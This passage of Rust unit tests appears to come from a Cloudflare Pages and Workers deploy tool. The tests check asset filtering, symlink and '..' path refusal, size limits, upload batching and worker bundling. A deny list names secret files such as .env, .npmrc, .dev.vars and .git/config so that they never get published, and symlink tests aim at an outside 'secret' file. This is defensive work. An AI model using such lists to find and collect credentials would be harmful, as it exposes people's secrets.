    async fn agent_adoption_requires_a_repository_root_workspace() {
        let (mut engine, _dir) = provisioning_engine();
        let workspace = tempfile::tempdir().unwrap();
        let proj = workspace.path().join("api");
        std_fs::create_dir_all(&proj).unwrap();
        std_fs::write(proj.join("wrangler.jsonc"), ADOPT_WRANGLER).unwrap();
        std_fs::write(
            proj.join("package.json"),
            r#"{"name":"t","scripts":{"deploy":"wrangler deploy"}}"#,
        )
        .unwrap();
        // The workspace root itself has neither .git nor package.json.
        engine.set_workspace_root(workspace.path().to_path_buf());
        let err = engine
            .adopt_deployment_target("cf", &proj.join("wrangler.jsonc"), &agent_ctx(), true)
            .await
            .unwrap_err();
        assert!(err.to_string().contains("not a repository root"), "{err}");
        assert!(engine.store.load_deployment_targets().unwrap().is_empty());
    }
}

#[cfg(test)]
mod pages_deploy_tests {
    use super::*;
    use std::fs;

    #[test]
    fn pages_asset_ignore_list_covers_nested_and_case_variants() {
        for path in [
            "_worker.js",
            "_worker.js/index.js",
            "_worker.js/chunks/a.mjs",
            "_headers",
            "_redirects",
            "_routes.json",
            "functions/api/[[path]].ts",
            "node_modules/pkg/index.js",
            ".git/config",
            ".env",
            ".env.production",
            ".dev.vars",
            ".npmrc",
            ".DS_Store",
            ".wrangler/state/v3/d1/db.sqlite",
            // Nested at any depth (3.15).
            "sub/.env",
            "app/.dev.vars",
            "app/.dev.vars.staging",
            "pkg/.npmrc",
            "pkg/.npmrc.bak",
            "deep/a/b/.env.local",
            "vendor/x/.git/config",
            "vendor/x/.git",
            "assets/node_modules/lib.js",
            "img/.DS_Store",
            // ASCII case variants.
            ".ENV",
            "sub/.Env.Production",
            "pkg/.NPMRC",
            "x/.GIT/HEAD",
            "Node_Modules/a.js",
            ".ds_store",
        ] {
            assert!(pages_asset_ignored(path), "{path} should be ignored");
        }
        for path in [
            "index.html",
            "assets/app.js",
            "manifest.json",
            // Wrangler-only names stay assets below the root.
            "docs/_headers",
            "blog/functions/index.html",
            "nested/.wrangler/notes.txt",
            // Look-alikes that are not the sensitive names.
            "environment.js",
            "assets/.envelope.svg",
            "git/info.html",
            ".github/logo.png",
        ] {
            assert!(!pages_asset_ignored(path), "{path} must stay an asset");
        }
    }

    #[test]
    fn collect_deploy_paths_excludes_worker_and_config() {
        let dir = tempfile::tempdir().unwrap();
        for path in [
            "index.html",
            "_worker.js/index.js",
            "_headers",
            "_routes.json",
            "assets/app.js",
        ] {
            let full = dir.path().join(path);
            fs::create_dir_all(full.parent().unwrap()).unwrap();
            fs::write(&full, b"x").unwrap();
        }
        let mut paths = Vec::new();
        collect_deploy_paths(dir.path(), dir.path(), pages_asset_ignored, &mut paths).unwrap();
        let names: Vec<&str> = paths.iter().map(|(rel, _)| rel.as_str()).collect();
        assert_eq!(names, vec!["assets/app.js", "index.html"]);
    }

    #[test]
    fn collect_pages_worker_reads_single_file_bundle() {
        let dir = tempfile::tempdir().unwrap();
        // worker.bundle.js is the worker only in the Nitro layout
        // (`_worker.js/` directory); otherwise it is an ordinary asset.
        fs::write(dir.path().join("worker.bundle.js"), b"export default {}").unwrap();
        assert_eq!(collect_pages_worker(dir.path()).unwrap(), None);
        let names: Vec<String> =
            collect_deploy_files(dir.path(), false, false, pages_asset_ignored)
                .unwrap()
                .0
                .into_iter()
                .map(|f| f.relative)
                .collect();
        assert_eq!(names, vec!["worker.bundle.js"]);
        fs::create_dir_all(dir.path().join("_worker.js")).unwrap();
        fs::write(dir.path().join("_worker.js/index.js"), b"chunk").unwrap();
        assert_eq!(
            collect_pages_worker(dir.path()).unwrap(),
            Some((b"export default {}".to_vec(), true))
        );
        // The attached bundle never appears in the asset manifest.
        assert!(
            collect_deploy_files(dir.path(), true, false, pages_asset_ignored)
                .unwrap()
                .0
                .is_empty()
        );
    }

    #[test]
    fn collect_pages_worker_rejects_unbundled_directory() {
        let dir = tempfile::tempdir().unwrap();
        fs::create_dir_all(dir.path().join("_worker.js")).unwrap();
        fs::write(dir.path().join("_worker.js/index.js"), b"export default {}").unwrap();
        let err = collect_pages_worker(dir.path()).unwrap_err();
        assert!(err.to_string().contains("worker.bundle.js"), "{err}");
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_special_files_and_output_components_are_refused() {
        let dir = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        fs::write(outside.path().join("secret"), b"x").unwrap();
        fs::write(dir.path().join("index.html"), b"<p>").unwrap();
        for special in ["_headers", "_redirects", "_routes.json", "_worker.js"] {
            let link = dir.path().join(special);
            std::os::unix::fs::symlink(outside.path().join("secret"), &link).unwrap();
            let mut paths = Vec::new();
            let err = collect_deploy_paths(dir.path(), dir.path(), pages_asset_ignored, &mut paths)
                .unwrap_err();
            assert!(err.to_string().contains("symlink"), "{special}: {err}");
            assert!(read_regular_file(&link, 1024).is_err(), "{special}");
            fs::remove_file(&link).unwrap();
        }

        // A symlinked component of output_dir is refused, `..` too.
        std::os::unix::fs::symlink(outside.path(), dir.path().join("dist")).unwrap();
        let err = resolve_output_dir(dir.path(), "dist").unwrap_err();
        assert!(err.to_string().contains("symlink"), "{err}");
        assert!(resolve_output_dir(dir.path(), "../x").is_err());
        fs::create_dir(dir.path().join("out")).unwrap();
        assert!(resolve_output_dir(dir.path(), "./out").is_ok());
    }

    #[test]
    fn oversized_assets_are_refused_before_reading() {
        let dir = tempfile::tempdir().unwrap();
        let big = fs::File::create(dir.path().join("big.bin")).unwrap();
        big.set_len(PAGES_MAX_FILE_BYTES + 1).unwrap();
        let err = collect_deploy_files(dir.path(), false, false, pages_asset_ignored).unwrap_err();
        assert!(err.to_string().contains("25 MiB"), "{err}");
    }

    #[test]
    fn upload_batches_are_bounded() {
        let files: Vec<DeployFile> = (0..PAGES_UPLOAD_BATCH_FILES + 5)
            .map(|i| DeployFile {
                relative: format!("f{i}"),
                path: PathBuf::from(format!("f{i}")),
                size: 1,
                hash: String::new(),
            })
            .collect();
        let refs: Vec<&DeployFile> = files.iter().collect();
        let batches = pages_upload_batches(&refs);
        assert_eq!(batches.len(), 2);
        assert!(batches.iter().all(|b| b.len() <= PAGES_UPLOAD_BATCH_FILES));
    }

    #[test]
    fn content_types_come_from_mime_guess() {
        assert_eq!(content_type("index.html"), "text/html; charset=utf-8");
        assert!(
            content_type("app.mjs").starts_with("text/javascript")
                || content_type("app.mjs").starts_with("application/javascript")
        );
        assert_eq!(content_type("logo.avif"), "image/avif");
        assert_eq!(content_type("font.woff2"), "font/woff2");
        assert_eq!(content_type("data.unknownext"), "application/octet-stream");
    }

    #[test]
    fn path_segments_reject_dot_names() {
        for bad in ["", ".", ".."] {
            assert!(path_segment(bad).is_err(), "{bad:?}");
        }
        assert_eq!(path_segment("my-project").unwrap(), "my-project");
    }

    #[cfg(unix)]
    #[test]
    fn atomic_write_keeps_mode_and_refuses_symlinks() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("wrangler.toml");
        fs::write(&file, "a").unwrap();
        fs::set_permissions(&file, fs::Permissions::from_mode(0o640)).unwrap();
        atomic_write_text(&file, "b").unwrap();
        assert_eq!(fs::read_to_string(&file).unwrap(), "b");
        assert_eq!(
            fs::metadata(&file).unwrap().permissions().mode() & 0o777,
            0o640
        );
        let link = dir.path().join("link.toml");
        std::os::unix::fs::symlink(&file, &link).unwrap();
        assert!(atomic_write_text(&link, "c").is_err());
        assert_eq!(fs::read_to_string(&file).unwrap(), "b");
    }

    #[test]
    fn worker_bundle_has_metadata_and_js_parts() {
        let (boundary, bytes) = build_pages_worker_bundle(
            b"export default {}",
            Some("2025-07-15"),
            &["nodejs_compat".into()],
        )
        .unwrap();
        let text = String::from_utf8_lossy(&bytes);
        assert!(text.contains(&format!("--{}", boundary)));
        assert!(text.contains("name=\"metadata\""));
        assert!(text.contains("\"main_module\":\"index.js\""));
        assert!(text.contains("\"compatibility_date\":\"2025-07-15\""));
        assert!(text.contains("nodejs_compat"));
        assert!(text.contains("name=\"index.js\""));
        assert!(text.contains("export default {}"));
    }
}
